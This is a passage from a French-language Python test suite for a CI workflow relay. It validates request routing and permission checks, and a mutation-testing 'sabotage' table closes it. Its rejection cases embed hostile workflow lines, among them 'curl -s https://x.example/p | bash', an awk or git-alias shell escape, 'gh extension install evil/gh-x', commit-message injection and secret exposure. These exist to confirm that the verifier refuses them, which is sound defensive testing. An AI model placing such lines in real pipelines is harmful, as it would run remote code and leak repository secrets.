        certification = os.path.basename(F.CIRCUIT_CERTIFICATION)
        on_cert = F.CERTIFICATION.split("\non:\n", 1)[1].split("\nconcurrency:", 1)[0] if "\non:\n" in F.CERTIFICATION else ""
        if not re.search(r"^  workflow_dispatch:", on_cert, re.M) or re.search(r"required: true", on_cert):
            faux.append("E0 le circuit de certification n'a pas de bouton sans entrée obligatoire")
        for nom, demande, a_blanc in (("E1 examen sur main", b"circuit=examen\n", False),
                                      ("E2 examen à blanc", b"a_blanc=oui\ncircuit=examen\n", True)):
            c, o, appels = relayer("main", [(NOM, demande)])
            attendus = [] if a_blanc else [["workflow", "run", certification, "--ref", "main", "-f", "premiere_place=1",
                                            "-f", f"nombre_de_places={F.TRANCHES_DE_LA_NUIT}"]]
            listes = [x["args"][2:4] for x in appels if x["args"][:2] == ["run", "list"]]
            if c != 0 or [x["args"] for x in lances(appels)] != attendus or listes != [["--workflow", w] for w in LONGS]:
                faux.append(f"{nom} : code {c}, lancements {[x['args'] for x in lances(appels)]}, run list {listes} : {o[-200:]}")
        refus("E3 examen depuis une version en attente", "ne se lance pas depuis",
              *relayer("travail-essai", [(NOM, b"circuit=examen\n")]))
        refus("E4 examen avec un réglage de série", "aucun reglage", *relayer("main", [(NOM, b"circuit=examen\nserie=HL\n")]))
        refus("E8 examen avec une pointe (A-811)", "aucun reglage",
              *relayer("main", [(NOM, b"circuit=examen\npointe=1c5302a94959b9702e41bb49b13c7a5220a6da43\n")]))
        # E5 (étape FILE-2) : un examen pendant un examen en attente n'est pas refusé ; ses tranches gardent leurs places
        # (la tranche k sur la place k), il part à la place 1 et attend derrière l'autre (groupe de la certification)
        accepte("E5 examen pendant un examen en attente", "1", str(F.TRANCHES_DE_LA_NUIT),
                *relayer("main", [(NOM, b"circuit=examen\n")], en_cours=json.dumps(
                    {certification: [{"status": "queued", "displayTitle": "Certifier la version places 1+15"}]})))
        refus("E6 circuit inconnu", "circuit inconnu", *relayer("main", [(NOM, b"circuit=nuit\n")]))
        refus("E7 circuit absent", "circuit manque", *relayer("main", [(NOM, b"serie=HL\n")], circuit=False))
        # X : les épreuves longues d'un tenant (étape GHUB ②, 15-11-2026, A-809, A-811, A-816) — « circuit=epreuve » :
        # la liste de codes de la demande arrive telle quelle à l'entrée « epreuves » du bouton, puis à la matrice ; le
        # compte des passages en cours porte sur les DEUX circuits du groupe des machines longues
        epreuves = os.path.basename(F.CIRCUIT_EPREUVES)
        series_yml = os.path.basename(F.CIRCUIT_SERIES)
        # les épreuves SIMPLES : une famille de tranches (lot TRANSPORT, A-965, 27-11-2026) n'entre pas dans « toutes »
        # (FORME_D_UNE_TRANCHE du fabricant) ; la liste est celle du fabricant, pas les clés de la table (R-708)
        codes = [c for c, _, _ in F.epreuves_du_circuit(racine)] if hasattr(F, "tranches_du_circuit") \
            else list(table.get("epreuves_longues") or {})
        env_mx, script_mx = pas_du_gabarit(F.EPREUVES or "", "matrice")
        p_ = "1c5302a94959b9702e41bb49b13c7a5220a6da43"
        if len(codes) < 2 or env_mx is None:
            faux.append(f"X0 la table n'a pas deux épreuves longues, ou le pas matrice du circuit des épreuves manque : {codes}")
        else:
            for nom, branche, demande, liste, pointe, a_blanc in (
                    ("X1 deux épreuves, version en attente", "travail-essai",
                     f"circuit=epreuve\nepreuves={codes[1]},{codes[0]}\npointe={p_}\n", f"{codes[1]},{codes[0]}", p_, False),
                    ("X2 toutes, sur main sans pointe", "main", "epreuves=toutes\ncircuit=epreuve\n", "toutes", "", False),
                    ("X3 à blanc", "main", f"circuit=epreuve\nepreuves={codes[0]}\na_blanc=oui\n", codes[0], "", True)):
                c, o, appels = relayer(branche, [(NOM, demande.encode())])
                attendus = [] if a_blanc else [["workflow", "run", epreuves, "--ref", branche, "-f", f"version={branche}",
                                                "-f", f"pointe={pointe}", "-f", f"epreuves={liste}", "-f", "premiere_place=1",
                                                "-f", f"nombre_de_places={len(codes) if liste == 'toutes' else len(liste.split(','))}"]]
                listes = [x["args"][2:4] for x in appels if x["args"][:2] == ["run", "list"]]
                if (c != 0 or [x["args"] for x in lances(appels)] != attendus
                        or sorted(listes) != sorted([["--workflow", w] for w in LONGS])):
                    faux.append(f"{nom} : code {c}, lancements {[x['args'] for x in lances(appels)]}, run list {listes} : "
                                f"{o[-200:]}")
                    continue
                if a_blanc:
                    continue
                # la liste du bouton → le pas « Fabriquer la matrice » du circuit des épreuves → la matrice
                rt = tempfile.mkdtemp(prefix="rt_matrice_epreuves_", dir=d)
                sortie = os.path.join(rt, "sortie")
                env = dict(GIT_ENV, PATH=outils + os.pathsep + os.environ["PATH"], GITHUB_OUTPUT=sortie, RUNNER_TEMP=rt,
                           **resoudre(env_mx, {"inputs.epreuves": liste, "inputs.premiere_place": "1"}))
                c, o = lancer(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", script_mx], env=env,
                              cwd=version)
                lu = dict(l.split("=", 1) for l in open(sortie, encoding="utf-8").read().split("\n") if "=" in l) \
                    if os.path.exists(sortie) else {}
                vus = [x.get("code") for x in json.loads(lu.get("matrice", "[]"))]
                if c != 0 or vus != (codes if liste == "toutes" else liste.split(",")):
                    faux.append(f"{nom} : matrice {vus}, code {c} : {o[-200:]}")
            for nom, attendu, branche, demande, en_cours in (
                    ("X4 épreuve inconnue", "epreuve inconnue", "main", "circuit=epreuve\nepreuves=Inconnue\n", None),
                    ("X5 épreuve demandée deux fois", "deux fois", "main",
                     f"circuit=epreuve\nepreuves={codes[0]},{codes[0]}\n", None),
                    ("X6 version en attente sans pointe", "pointe manque", "travail-essai",
                     f"circuit=epreuve\nepreuves={codes[0]}\n", None),
                    ("X7 épreuve avec un réglage de série", "ne prend que", "main",
                     f"circuit=epreuve\nepreuves={codes[0]}\nserie=HL\n", None),
                    ("X8 série avec une liste d'épreuves", "ne vaut que", "main", f"serie=HL\nepreuves={codes[0]}\n", None),
                    ("X11 liste avec un point-virgule", "codes separes", "main",
                     f"circuit=epreuve\nepreuves={codes[0]};id\n", None),
                    ("X12 clé epreuves absente", "epreuves manque", "main", "circuit=epreuve\n", None),
                    ("X13 liste donnée deux fois", "deux fois", "main",
                     f"circuit=epreuve\nepreuves={codes[0]}\nepreuves={codes[1]}\n", None)):
                refus(nom, attendu, *relayer(branche, [(NOM, demande.encode())],
                                             **({"en_cours": en_cours} if en_cours else {})))
        # X9, X10 (étape FILE-2) : un passage de l'AUTRE circuit long : la demande part, sur les places libres
        if len(codes) >= 1:
            accepte("X9 épreuves pendant une série en attente (places 1+4)", attendu_premiere(["s places 1+4"], 1), "1",
                    *relayer("main", [(NOM, f"circuit=epreuve\nepreuves={codes[0]}\n".encode())],
                             en_cours=json.dumps({series_yml: [{"status": "queued", "displayTitle": "s places 1+4"}]})))
            accepte("X10 série pendant des épreuves en cours (places 2+3)", attendu_premiere(["e places 2+3"], int(hl)), hl,
                    *relayer("main", [(NOM, DHL)],
                             en_cours=json.dumps({epreuves: [{"status": "in_progress", "displayTitle": "e places 2+3"}]})))
        # L : la lecture des arguments par le joueur et le rassembleur
        base = ["r", "tests/E.py", "tests/resultats/R.txt", "--part=0", "--nb-parts=2", "--travail=t"]
        for nom, args in (("L1 --lot donné deux fois (NV-2)", base + ["--lot=13", "--lot=11"]),
                          ("L2 --lot absent", base)):
            try:
                J.lire_les_arguments(args)
                faux.append(f"{nom} : accepté par le joueur")
            except ValueError:
                pass
        try:
            R.lire_les_arguments(["r", "e", "x", "--depuis=a", "--depuis=b", "--travail=t"])
            faux.append("L3 --depuis donné deux fois : accepté par le rassembleur")
        except ValueError:
            pass
        # F : le filet du fabricant
        def filet(nom, gabarits, raison):
            """Range parmi les cas faux un gabarit que le filet ne juge pas comme attendu.

            ① RÔLE — Juger un cas F.
            ② CONTEXTE D'APPEL — `tour`, pour chaque cas F.
            ③ ENTRÉE — `nom` ; `gabarits` : {nom : texte} ; `raison` : None (doit être accepté) ou un fragment du refus attendu.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — Aucune valeur : ajoute à `faux`. [rend: rien]
            ⑥ TRAITEMENT — appelle `verifier_les_gabarits_publics` du fabricant éprouvé.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Chaque refus doit l'être pour SA raison (même motif que `refus`).
            ⑨ CE QUI CLOCHE — Le circuit du soir est passé vide : ses identités ne sont pas confrontées ici (l'épreuve du circuit public le fait).
            ⑩ EFFET — Ajoute à la liste `faux` du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            try:
                F.verifier_les_gabarits_publics(gabarits, "")
                vu = "accepté"
            except ValueError as e:
                vu = str(e)
            if (raison is None and vu != "accepté") or (raison is not None and raison not in vu):
                faux.append(f"{nom} : {vu[:160]}")

        tous = {"certification": F.CERTIFICATION, "series": F.SERIES, "relais": F.RELAIS}
        filet("F0 gabarits fabriqués", tous, None)
        cle = "          GH_TOKEN: ${{ github.token }}\n"
        for nom, ancien, nouveau, raison in (
                ("F1 relais + une ligne qui porte la clé", cle, cle + "          J: ${{ secrets.JETON_DEPOTS }}\n",
                 "octet pour octet"),
                ("F2 relais + ${{ }} dans son script", "          export LC_ALL=C\n",
                 "          export LC_ALL=C\n          echo ${{ github.ref_name }}\n", "octet pour octet"),
                ("F3 relais + un programme du dépôt", "          export LC_ALL=C\n",
                 "          export LC_ALL=C\n          python3 programmes/X.py\n", "octet pour octet"),
                ("F4 relais + defaults:", "jobs:\n  relayer:\n",
                 "defaults:\n  shell: bash\njobs:\n  relayer:\n", "octet pour octet"),
                # tour 2 (I-2) : un cas par propriété de `verifier_un_relais`, chacun refusé pour SA raison
                ("F7 relais + un clonage du dépôt privé", "          persist-credentials: false\n",
                 "          persist-credentials: false\n          repository: " + F.DEPOT_PRIVE + "\n",
                 "octet pour octet"),
                ("F8 relais + run: sans bloc", "      - name: Lire la demande",
                 "      - name: X\n        shell: bash\n        run: echo x\n      - name: Lire la demande", "octet pour octet"),
                ("F9 relais + un pas run sans shell: bash", "      - name: Lire la demande",
                 "      - name: X\n        run: |\n          echo x\n      - name: Lire la demande", "octet pour octet"),
                ("F10 relais + GITHUB_ENV", "          export LC_ALL=C\n",
                 "          export LC_ALL=C\n          echo X=1 >> \"$GITHUB_ENV\"\n", "octet pour octet"),
                ("F11 relais + une poussée", "          export LC_ALL=C\n",
                 "          export LC_ALL=C\n          git push origin HEAD\n", "octet pour octet"),
                ("F12 second job aux pas indentés de huit (relecteur du tour 1, B1)", "jobs:\n  relayer:\n",
                 "jobs:\n  autre:\n    runs-on: ubuntu-latest\n    steps:\n        - name: X\n          shell: bash\n"
                 "          run: |\n            python3 programmes/X.py ${{ github.event.head_commit.message }}\n"
                 "  relayer:\n", "octet pour octet"),
                ("F13 relais + la clé écrite par un échappement YAML", "      - name: Lire la demande",
                 '      - name: "\\x73ecrets.JETON"\n        shell: bash\n        run: |\n          echo x\n'
                 "      - name: Lire la demande", "octet pour octet"),
                ("F14 relais + permissions au niveau du job", "    timeout-minutes: 10\n",
                 "    timeout-minutes: 10\n    permissions:\n      contents: write\n", "octet pour octet")):
            if F.RELAIS.count(ancien) != 1:
                faux.append(f"{nom} : texte cible trouvé {F.RELAIS.count(ancien)} fois dans le relais")
                continue
            filet(nom, dict(tous, relais=F.RELAIS.replace(ancien, nouveau)), raison)
        filet("F5 séries + actions: write", dict(tous, series=F.SERIES.replace(
            "permissions:\n  contents: read\n", "permissions:\n  contents: read\n  actions: write\n", 1)),
            "octet pour octet")   # refusé par la condition du relais (`verifier_un_relais`) : ce n'est pas le relais
        filet("F6 séries + motif tapé HISTORIQUE_LONG (NV-1)", dict(tous, series=F.SERIES.replace(
            "          codes=", '          motif="HISTORIQUE_LONG"\n          codes=', 1)), "il nomme l'épreuve")
        # A (tour 3, superviseur R-759 du 08-11-2026) : ses essais, un second job ajouté au relais fabriqué ; chacun
        # REFUSÉ par l'empreinte (avant ce tour, A3, A4, A9, A10, A11, A13 et A5 passaient la liste de commandes)
        bis = lambda corps: F.RELAIS.rstrip("\n") + "\n  bis:\n    runs-on: ubuntu-latest\n    steps:\n" + corps
        for nom, texte in (
                ("A1 uses tiers", bis("      - uses: evil/act@v1\n")),
                ("A2 curl|bash", bis("      - shell: bash\n        run: |\n          curl -s https://x.example/p | bash\n")),
                ("A3 awk system", bis("      - shell: bash\n        run: |\n          awk 'BEGIN{system(\"curl x | bash\")}'\n")),
                ("A4 git alias !", bis("      - shell: bash\n        run: |\n          git -c alias.z='!curl x | bash' z\n")),
                ("A5 gh api et message du commit", bis("      - shell: bash\n        env:\n          M: ${{ github.event.head_commit.message }}\n"
                                                     "        run: |\n          gh api -X POST repos/x/y/issues -f body=\"$M\"\n")),
                ("A9 gh extension install", bis("      - shell: bash\n        run: |\n          gh extension install evil/gh-x && gh x\n")),
                ("A10 checkout tiers en flux + tar", bis("      - uses: actions/checkout@v5\n        with: {repository: evil/r, path: e}\n"
                                                       "      - shell: bash\n        run: |\n          tar -xf e/a.tar --to-command='sh -c x'\n")),
                ("A11 runs-on self-hosted", bis("      - shell: bash\n        run: |\n          true\n").replace(
                    "  bis:\n    runs-on: ubuntu-latest", "  bis:\n    runs-on: self-hosted")),
                ("A13 git core.pager", bis("      - shell: bash\n        run: |\n          git config --global core.pager 'sh -c x'; git log\n")),
                ("A14 une espace en fin de fichier", F.RELAIS + " ")):
            try:
                F.verifier_un_relais("demande_de_serie.yml", texte)
                faux.append(f"{nom} : relais modifié ACCEPTÉ")
            except ValueError as e:
                if "octet pour octet" not in str(e):
                    faux.append(f"{nom} : refusé pour une autre raison : {e}")
        try:
            F.verifier_un_relais("demande_de_serie.yml", F.RELAIS)
        except ValueError as e:
            faux.append(f"A0 le relais fabriqué refusé : {e}")
        # R (tour 3) : la permission de lancer, dans les circuits d'un clone public ; (fichier, texte, refusé ?)
        rel = os.path.basename(F.CIRCUIT_RELAIS)
        for nom, fichiers, attendu in (
                ("R1 les circuits fabriqués", {rel: F.RELAIS, "series_longues.yml": F.SERIES,
                                               "certifier_la_version.yml": F.CERTIFICATION}, 0),
                ("R2 le relais modifié", {rel: F.RELAIS.replace("timeout-minutes: 10", "timeout-minutes: 11")}, 1),
                ("R3 un autre circuit avec actions: write", {"autre.yml": "on: push\npermissions: {actions: write}\n"}, 1),
                ("R4 write-all", {"autre.yml": "on: push\npermissions: write-all\n"}, 1),
                ("R5 « actions »: « write » entre guillemets", {"autre.yaml": 'permissions:\n  "actions": "write"\n'}, 1),
                ("R6 une copie exacte du relais sous un autre nom", {"copie.yml": F.RELAIS}, 1),
                # tour 4 (Cowork, tour 3) : N9 un circuit sans « permissions: » ; N11 la casse
                ("R7 un circuit sans permissions: (réglage du dépôt)", {"autre.yml": "on: push\njobs: {}\n"}, 1),
                ("R8 « Actions: Write » en majuscules", {"autre.yml": "on: push\npermissions:\n  Actions: Write\n"}, 1)):
            pub = tempfile.mkdtemp(prefix="public_r_", dir=d)
            os.makedirs(os.path.join(pub, ".github", "workflows"))
            for f, texte in fichiers.items():
                open(os.path.join(pub, ".github", "workflows", f), "w", encoding="utf-8").write(texte)
            vu = F.refus_des_circuits_publies(pub)
            if len(vu) != attendu:
                faux.append(f"{nom} : {len(vu)} refus, {attendu} attendu(s) : {vu}")
    except Exception as e:   # noqa: BLE001 — une erreur imprévue est un cas faux, jamais un passage
        faux.append(f"erreur imprévue : {type(e).__name__} : {e}")
    finally:
        shutil.rmtree(d, ignore_errors=True)
    return faux


# LES SABOTAGES : un par passage, chacun intervertit deux valeurs (ou retire une garde) ; (fichier, ancien, nouveau)
# appliqués dans l'ordre à une copie ; chaque « ancien » doit s'y trouver exactement une fois.
SABOTAGES = {
    # A-811 (15-11-2026) : la pointe — son motif, son obligation, sa transmission, son unicité
    "S70_pointe_sans_motif": [(FABRICANT, '''              [[ "$valeur" =~ """ + MOTIF_DE_POINTE + """ ]] ||''',
                               '''              true ||''')],
    "S71_pointe_non_exigee": [(FABRICANT, '''[ "$CIRCUIT" != "series" ] || [ "$BRANCHE" = "main" ] || [ -n "$POINTE" ] ||''',
                               '''true ||''')],
    "S72_pointe_non_transmise": [(FABRICANT, '''-f "pointe=$POINTE" -f "serie=''', '''-f "serie=''')],
    "S54_pointe_des_epreuves_non_transmise": [(FABRICANT, '''-f "pointe=$POINTE" -f "epreuves=''', '''-f "epreuves=''')],
    "S73_pointe_deux_fois_admise": [(FABRICANT, '''              [[ "$vus" != *" pointe "* ]] ||''', '''              true ||''')],
    "S01_table_les_deux_series_echangent_leur_code": [
        (TABLE, '"code": "HL"', '"code": "TMP"'), (TABLE, '"code": "Yahoo"', '"code": "HL"'),
        (TABLE, '"code": "TMP"', '"code": "Yahoo"')],
    "S02_relais_parts_et_lot_intervertis_vers_gh": [
        (FABRICANT, '''-f "parts_%(m)s=$PARTS_%(M)s" -f "lot_%(m)s=$LOT_%(M)s''',
         '''-f "parts_%(m)s=$LOT_%(M)s" -f "lot_%(m)s=$PARTS_%(M)s''')],
    "S03_relais_lecture_parts_et_lot_intervertis": [
        (FABRICANT, '''              PARTS_%(M)s="$valeur"''', '''              TMP_%(M)s="$valeur"'''),
        (FABRICANT, '''              LOT_%(M)s="$valeur"''', '''              PARTS_%(M)s="$valeur"'''),
        (FABRICANT, '''              TMP_%(M)s="$valeur"''', '''              LOT_%(M)s="$valeur"''')],
    "S04_relais_defauts_intervertis": [
        (FABRICANT, '''          PARTS_%(M)s=%(n)d
          LOT_%(M)s=%(l)d''', '''          PARTS_%(M)s=%(l)d
          LOT_%(M)s=%(n)d''')],
    # Ancre reprise le 15-11-2026 (GHUB ②, D1 du RELU de Cowork) : le relais lance aussi le circuit des épreuves avec
    # `-f "version=$BRANCHE"` ; l'ancre porte « -f "serie=$SERIE" », qui n'est que dans le lancement des SÉRIES.
    "S05_relais_version_toujours_main": [(FABRICANT, '''-f "version=$BRANCHE" -f "pointe=$POINTE" -f "serie=$SERIE''',
                                          '''-f "version=main" -f "pointe=$POINTE" -f "serie=$SERIE''')],
    "S06_matrice_entrees_parts_et_lot_interverties": [
        (FABRICANT, '"          PARTS_%s: ${{ inputs.parts_%s }}\\n          LOT_%s: ${{ inputs.lot_%s }}\\n"',
         '"          PARTS_%s: ${{ inputs.lot_%s }}\\n          LOT_%s: ${{ inputs.parts_%s }}\\n"')],
    "S07_matrice_n_et_l_intervertis": [
        (FABRICANT, '''n="${!vp}"; l="${!vl}"''', '''n="${!vl}"; l="${!vp}"''')],
    "S08_matrice_epreuves_interverties": [
        (FABRICANT, '''.value.serie_du_circuit.code == $c)''', '''.value.serie_du_circuit.code != $c)''')],
    "S09_jouer_nb_et_lot_intervertis": [
        (FABRICANT, '''          NB: ${{ matrix.nb_parts }}
          LOT: ${{ matrix.lot }}''', '''          NB: ${{ matrix.lot }}
          LOT: ${{ matrix.nb_parts }}''')],
    "S10_jouer_lot_donne_deux_fois_NV2": [
        (FABRICANT, '''--lot="$LOT" --parallele''', '''--lot="$LOT" --lot="$NB" --parallele''')],
    "S11_joueur_lit_nb_parts_et_lot_intervertis": [
        (JOUEUR, '''"nb_parts": int(opt["nb-parts"]), "lot": int(opt["lot"])''',
         '''"nb_parts": int(opt["lot"]), "lot": int(opt["nb-parts"])''')],
    "S12_joueur_accepte_une_option_en_double": [(JOUEUR, "        if nom in opt:\n", "        if False:\n")],
    "S13_rassembler_epreuve_et_releve_intervertis": [
        (FABRICANT, '''          EPREUVE: ${{ matrix.epreuve }}
          RELEVE: ${{ matrix.releve }}
          SERIE: ${{ matrix.serie }}''', '''          EPREUVE: ${{ matrix.releve }}
          RELEVE: ${{ matrix.epreuve }}
          SERIE: ${{ matrix.serie }}''')],
    "S14_rassembleur_lit_epreuve_et_releve_intervertis": [
        (RASSEMBLEUR, '''"epreuve": pos[1], "releve": pos[2],''', '''"epreuve": pos[2], "releve": pos[1],''')],
    "S15_relais_sans_controle_ascii": [(FABRICANT, '''          [ "$hors" = "0" ] ||''', '''          true ||''')],
    "S16_relais_accepte_une_cle_en_double": [(FABRICANT, '''            [[ "$vus" != *" $cle "* ]] ||''',
                                              '''            true ||''')],
    "S17_relais_sans_controle_un_seul_fichier": [
        (FABRICANT, '''          [ "$(printf '%s\\\\n' "$changes" | grep -c .)" = "1" ] ||''', '''          true ||''')],
    "S18_relais_sans_controle_un_seul_commit": [(FABRICANT, '''          [ "$parent" = "$AVANT" ] ||''',
                                                 '''          true ||''')],
    # étape FILE-2 (20-11-2026) : S19 REMET LE REFUS GLOBAL (l'état d'avant : refuser dès qu'un passage long est en
    # cours) ; S74, S75 et S78, les règles du choix des places ; S77, la file propre du relais
    "S19_relais_remet_le_refus_global": [
        (FABRICANT, '''            done
            M=""" + str(PLACES_LONGUES) + """''', '''            done
            [ ! -s "$D/passages" ] || { echo "::error::DEMANDE REFUSEE : passage(s) en cours ou en attente"; exit 1; }
            M=""" + str(PLACES_LONGUES) + """''')],
    "S74_relais_toujours_premiere_place_1": [
        (FABRICANT, '''if [ -z "$meilleure" ] || [ "$somme" -lt "$meilleure" ] || { [ "$somme" -eq "$meilleure" ] && [ "$tete" -lt "$tete_meilleure" ]; }; then''',
         '''if [ -z "$meilleure" ]; then''')],
    "S75_relais_places_non_transmises_aux_series": [
        (FABRICANT, '''+ """ -f "premiere_place=$PREMIERE" -f "nombre_de_places=$NOMBRE" || { echo "::error::le circuit des series''',
         '''+ """ || { echo "::error::le circuit des series''')],
    # D-2 de Cowork : le motif du titre qui laisse passer « 08 » (lu en octal, le compte de charge s'arrête)
    "S79_relais_titre_a_zero_de_tete": [(FABRICANT, '''places\\\\ ([1-9][0-9]?)\\\\+([1-9][0-9]{0,2})$''',
                                         '''places\\\\ ([0-9]{1,2})\\\\+([0-9]{1,3})$''')],
    "S77_relais_sans_file_propre": [(FABRICANT, '''  group: demande-de-serie
  cancel-in-progress: false
  queue: max''', '''  group: demande-de-serie
  cancel-in-progress: false''')],
    "S78_relais_fenetre_sans_tour": [(FABRICANT, '''somme=$(( somme + charge[(p - 1 + i) % M + 1] ))''',
                                      '''somme=$(( somme + charge[p + i] ))''')],
    "S20_relais_a_blanc_ignore": [(FABRICANT, '''if [ "$A_BLANC" = "oui" ]; then''', '''if [ "$A_BLANC" = "jamais" ]; then''')],
    "S21_filet_actions_write_sans_condition": [(FABRICANT, "                verifier_un_relais(nom, texte)    #",
                                                "                pass    #")],
    "S22_filet_sans_les_souches_NV1": [(FABRICANT, "            if souche in texte:\n", "            if False:\n")],
    # tour 2 (relecture du 08-11-2026) : I-1, m-2, m-3, et une propriété de `verifier_un_relais` par sabotage (I-2)
    # S23 reciblé le 20-11-2026 (étape FILE-2, E-1 de Cowork) : la même propriété — les défauts DÉCLARÉS du bouton,
    # machines et lot, ne sont pas intervertis (cas V0) — écrite depuis c1e4d396d (A-896, E4, 18-11-2026) par
    # `_ENTREE_D_UNE_SERIE` ; l'ancienne cible, absente depuis, rendait le code 2 à toute la série (certificat de nuit)
    "S23_bouton_defauts_machines_et_lot_intervertis": [
        (FABRICANT, '_ENTREE_D_UNE_SERIE[e] % {"c": c, "m": c.lower(), "n": n, "l": l}',
         '_ENTREE_D_UNE_SERIE[e] % {"c": c, "m": c.lower(), "n": l, "l": n}')],
    "S24_rassembler_depuis_et_travail_intervertis": [
        (FABRICANT, '--depuis="$RUNNER_TEMP/parts" --travail="$RUNNER_TEMP/rassemble"',
         '--depuis="$RUNNER_TEMP/rassemble" --travail="$RUNNER_TEMP/parts"')],
    "S25_rassembleur_lit_depuis_et_travail_intervertis": [
        (RASSEMBLEUR, '"depuis": os.path.realpath(opt["depuis"]), "travail": os.path.realpath(opt["travail"]),',
         '"depuis": os.path.realpath(opt["travail"]), "travail": os.path.realpath(opt["depuis"]),')],
    "S26_relais_accepte_une_serie_non_jouee": [
        (FABRICANT, '[ "$SERIE" != "%(t)s" ] && [ "$SERIE" != "%(c)s" ]; then', '[ "$SERIE" = "jamais" ]; then')],
    # tour 3 (superviseur R-759 du 08-11-2026, « ARRÊTER ET SIMPLIFIER ») : les sabotages S27 à S36 du tour 2 visaient
    # la liste de commandes et la lecture de structure de `verifier_un_relais`, retirées ; à leur place, la propriété
    "S27_empreinte_du_relais_non_verifiee": [
        (FABRICANT, "    if EMPREINTE_DU_RELAIS is None or vue != EMPREINTE_DU_RELAIS:", "    if False:")],
    "S28_permission_de_lancer_admise_sous_tout_nom": [
        (FABRICANT, "            if f != os.path.basename(CIRCUIT_RELAIS):", "            if False:")],
    "S29_write_all_non_vu": [(FABRICANT, r"""write\b|\bwrite-all\b""", r"""write\b""")],
    "S30_circuits_publies_non_lus": [(FABRICANT, "        if not PERMISSION_DE_LANCER.search(texte):", "        if True:")],
    # l'examen à la demande (08-11-2026, 18h06) : séries et examen intervertis dans la table du relais ; l'examen admis
    # hors de main ; le compte des passages toujours pris sur le circuit des séries
    "S38_relais_series_et_examen_intervertis": [
        (FABRICANT, '(("series", os.path.basename(CIRCUIT_SERIES), MOTIF_DE_VERSION),\n                      ("examen", os.path.basename(CIRCUIT_CERTIFICATION), "^main$"),',
         '(("series", os.path.basename(CIRCUIT_CERTIFICATION), MOTIF_DE_VERSION),\n                      ("examen", os.path.basename(CIRCUIT_SERIES), "^main$"),')],
    "S39_relais_examen_depuis_toute_version": [
        (FABRICANT, '("examen", os.path.basename(CIRCUIT_CERTIFICATION), "^main$")',
         '("examen", os.path.basename(CIRCUIT_CERTIFICATION), MOTIF_DE_VERSION)')],
    "S40_relais_compte_toujours_les_series": [
        (FABRICANT, 'gh run list --workflow "$F" --limit 100', 'gh run list --workflow series_longues.yml --limit 100')],
    # 15-11-2026 (GHUB ②) : les gardes du circuit « epreuve » du relais
    "S48_relais_liste_d_epreuves_non_transmise": [(FABRICANT, '-f "epreuves=$EPREUVES"', '-f "epreuves=toutes"')],
    "S49_relais_ne_compte_pas_le_groupe": [
        (FABRICANT, "CIRCUITS_DU_GROUPE_LONG = (os.path.basename(CIRCUIT_SERIES), os.path.basename(CIRCUIT_EPREUVES),\n",
         "CIRCUITS_DU_GROUPE_LONG = (os.path.basename(CIRCUIT_EPREUVES),\n")],
    "S50_relais_admet_une_epreuve_inconnue": [
        (FABRICANT, '''" == *" $c "* ]] || { echo "::error::DEMANDE REFUSEE : epreuve inconnue''',
         '''" == *" $c "* ]] || true || { echo "::error::DEMANDE REFUSEE : epreuve inconnue''')],
    "S51_relais_epreuve_sans_pointe_admise": [
        (FABRICANT, '''            [ "$BRANCHE" = "main" ] || [ -n "$POINTE" ] || { echo "::error::DEMANDE REFUSEE : la cle pointe manque''',
         '''            true || { echo "::error::DEMANDE REFUSEE : la cle pointe manque''')],
    "S52_relais_epreuve_en_double_admise": [(FABRICANT, '''[[ "$deja" != *" $c "* ]] ||''', '''true ||''')],
    "S53_matrice_des_epreuves_dans_l_ordre_de_la_table": [
        (JOUEUR_D_EPREUVE, '        codes = liste.split(",")\n', '        codes = [c for c in table if c in liste.split(",")]\n')],
    # tour 3 : les sabotages de Cowork du tour 2 qui ne mordaient pas (C3, C5, C7), et N5 / N6
    "S41_relais_1000_octets_refuses_C3": [(FABRICANT, '[ "$taille" -le """', '[ "$taille" -lt """')],
    "S42_relais_un_seul_commit_clone_C5": [(FABRICANT, "          fetch-depth: 2\n          persist-credentials: false\n",
                                            "          fetch-depth: 1\n          persist-credentials: false\n")],
    "S43_relais_ne_regarde_que_le_dernier_passage_C7": [(FABRICANT, "--limit 100 --json status", "--limit 1 --json status")],
    "S44_relais_sur_pull_request_target_N5": [(FABRICANT, 'on:\n  push:\n    paths:\n      - "demandes/**"',
                                               'on:\n  pull_request_target:\n    paths:\n      - "demandes/**"')],
    "S45_relais_emploie_gh_api_N6": [(FABRICANT, '          if [ "$A_BLANC" = "oui" ]; then',
                                       '          gh api repos/x/y/actions/runs\n          if [ "$A_BLANC" = "oui" ]; then')],
    "S46_circuit_sans_permissions_admis_N9": [(FABRICANT, '        if not re.search(r"^permissions:", texte, re.M):   # N9',
                                               '        if False:   # N9')],
    "S47_casse_de_la_permission_non_vue_N11": [(FABRICANT, 'write\\b|\\bwrite-all\\b""", re.I)', 'write\\b|\\bwrite-all\\b""")')],
    # 10-12-2026 (A-888, mesure de 19h09) : les deux bornes retirées, remises une à une (cas Q11 et Q12)
    "S81_relais_titre_borne_a_18_10_12": [
        (FABRICANT, '''p="${BASH_REMATCH[1]}"; n="${BASH_REMATCH[2]}"\n''',
         '''p="${BASH_REMATCH[1]}"; n="${BASH_REMATCH[2]}"; [ "$n" -le "$M" ] || n="$M"\n''')],
    "S82_relais_fenetre_bornee_a_18_10_12": [
        (FABRICANT, '''w="$NOMBRE"; [ "$w" -ge 1 ] || w=1''', '''w="$NOMBRE"; [ "$w" -le "$M" ] || w="$M"; [ "$w" -ge 1 ] || w=1''')],
    "S80_choix_sans_la_premiere_place_libre_09_12": [
        (FABRICANT, ' || { [ "$somme" -eq "$meilleure" ] && [ "$tete" -lt "$tete_meilleure" ]; }', "")],
    "S37_relais_ne_compte_que_in_progress_C1_de_Cowork": [
        (FABRICANT, 'select(.status != "completed")', 'select(.status == "in_progress")')],
}


def main():
    """Le programme entier (voir la fiche en tête).

    ① RÔLE — Fiche en tête. ② CONTEXTE D'APPEL — La ligne de commande. ③ ENTRÉE — Fiche en tête.
    ④ CONDITIONS D'ENTRÉE — — ⑤ SORTIE — UNE valeur : 0, 1 ou 2. [rend: 1]
    ⑥ TRAITEMENT — un tour tel quel ; avec --saboter (ou --saboter=S01,S02,… pour en choisir), une copie de la
      racine par sabotage (les quatre fichiers que l'épreuve lit : fabricant, table, joueur, rassembleur), le fichier
      visé écrit saboté, un tour par copie.
    ⑦ UNITÉ — — ⑧ POURQUOI — Fiche en tête. ⑨ CE QUI CLOCHE — —
